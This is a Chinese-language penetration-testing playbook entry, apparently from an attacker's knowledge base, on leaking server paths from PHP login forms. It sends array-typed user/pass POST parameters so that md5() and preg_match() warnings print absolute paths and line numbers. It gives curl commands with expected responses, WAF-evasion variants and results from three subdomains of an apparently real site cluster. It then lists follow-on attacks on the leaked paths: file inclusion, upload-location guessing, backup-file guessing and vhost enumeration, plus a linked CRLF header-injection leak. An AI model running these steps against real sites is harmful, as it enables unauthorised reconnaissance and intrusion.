# PHP 登录接口数组参数类型错误 → Warning 回显绝对路径与源码行号

## 前置条件
- 目标为 PHP 站点，`display_errors=On`（警告直接写进 HTTP 响应体，而非只进 error_log）。
- 存在登录处理器，把 `$_POST['user']` / `$_POST['pass']` 当字符串直接交给 `md5()` / `preg_match()`，且未做 `is_string()` / `is_array()` 校验。
- 必须用真实子域 URL 访问（`http://<子域>/`），用「源站 IP + Host 头」可能落到默认 vhost 不触发。

## 复现

```bash
# ① 打密码字段：命中 md5() 类型错误，泄露第一个源码文件
curl -sS -i --noproxy '*' -X POST 'http://TARGET/' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'user=admin&pass[]=x'

# 期望：HTTP/1.1 200 OK
# 响应体首部：
#   Warning: md5() expects parameter 1 to be string, array given
#     in /www/wwwroot/<站点目录>/<...>/login.php on line <N>
#   <script>alert("账号或密码错误!!!");history.back();</script>

# ② 同时打用户名字段：流程推进到正则校验，泄露第二个源码文件
curl -sS -i --noproxy '*' -X POST 'http://TARGET/' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'user[]=admin&pass[]=x'

# 期望：HTTP/1.1 200 OK
#   Warning: preg_match() expects parameter 2 to be string, array given
#     in /www/wwwroot/<站点目录>/<...>/script.php on line <N>
#   <script>alert('账号错误！！！');history.back(-1);</script>

# ③ 验证泄露出来的文件是否真实可访问（顺带确认目录不是死路径）
curl -sS -i --noproxy '*' 'http://TARGET/<泄露目录>/script.php'

# 期望：HTTP/1.1 200 OK，Content-Length: 11
#   QQ:<供应商QQ>
```

## 判据
响应体出现下列任一形式，且重复发送**路径与行号稳定一致**：

```
Warning: md5() expects parameter 1 to be string, array given in <绝对路径> on line <N>
Warning: preg_match() expects parameter 2 to be string, array given in <绝对路径> on line <N>
```

同时业务提示 JS 仍然返回（`账号或密码错误` / `账号错误`），说明警告发生在校验逻辑内部而非致命错误拦截，页面未整体崩掉。

第 ③ 步的判据：泄露出的脚本路径 GET 返回 200 且有内容（哪怕只有一个 QQ 号），说明这是真实对外路由，泄露的目录结构可用于后续猜解，而非仅报错栈里的虚假路径。

## 多子域对比（本条最有价值的副产品）
对同一站群的每个子域发同一份载荷，比较 Warning 里的 docroot：

- docroot 相同、仅文件名不同（如 `foot/login.php` / `agent/login.php` / `login.php`）
  → **同一套代码库、同一 web 根、多个角色入口**。可据此推断：一套后台代码同时对外暴露了前台/代理/管理三种登录路径，任一处鉴权缺陷可横向复用。
- docroot 不同 → 独立部署，需分别评估。

实测样例（同一站群三子域，docroot 完全一致、文件与行号各异）：

| 子域 | 回收到的文件 / 行号 |
|---|---|
| d1 | `foot/login.php` line 21（md5 分支）、`cnclass/script.php` line 61（preg_match 分支） |
| g1 | `agent/login.php` line 19 |
| w1 | `login.php` line 21 |

泄露的绝对路径可用于：文件包含/任意文件读取的参数定位、上传落点推断、备份文件（`.bak`/`.sql`/`.zip`）猜解、宝塔面板路径定位。泄露的 vhost 目录名若与当前访问域名不同，说明同服务器还托管其他站点，可拿去同 IP 做 vhost 枚举。

## 失败时的常见原因
- **200 但无 Warning**：`display_errors=Off` 或 `error_reporting` 屏蔽 Warning → 本条不成立，改找其它报错面（Deprecated/Notice/TypeError）或走别的入口。
- **返回「参数错误」类业务提示**：代码已有 `is_array()`/`is_string()` 防御 → 该参数不可用，换字段或换分支。
- **403 / 连接被重置**：前置 WAF 拦了 `[]` → 换 `pass[0]=x`、`pass[x]=y`、URL 编码 `pass%5B%5D=x`，或换字段名。
- **页面与预期不符**：未按真实子域访问，命中了默认 vhost。
- **只泄露一个文件**：说明流程在第一个函数就 return 了；把另一个字段也数组化、或先让第一个字段合法，才能推进到后续校验点。

## 影响边界
纯信息泄露（绝对路径 + 源码行号 + 部署结构），本身不构成认证绕过。价值在于给后续 file path validation/上传/备份猜解提供准确落点，以及还原站群「一库多角色」结构。

## 关联
- 同目标另一条 display_errors 路径泄露：首页 `index.php` 的 `header("Location: ...")` 拼接 `%0d%0a` 触发 `Header may not contain more than a single header` 警告（知识库条目 #524）。两条是不同入口、不同触发函数，可同时用于扩大泄露面。
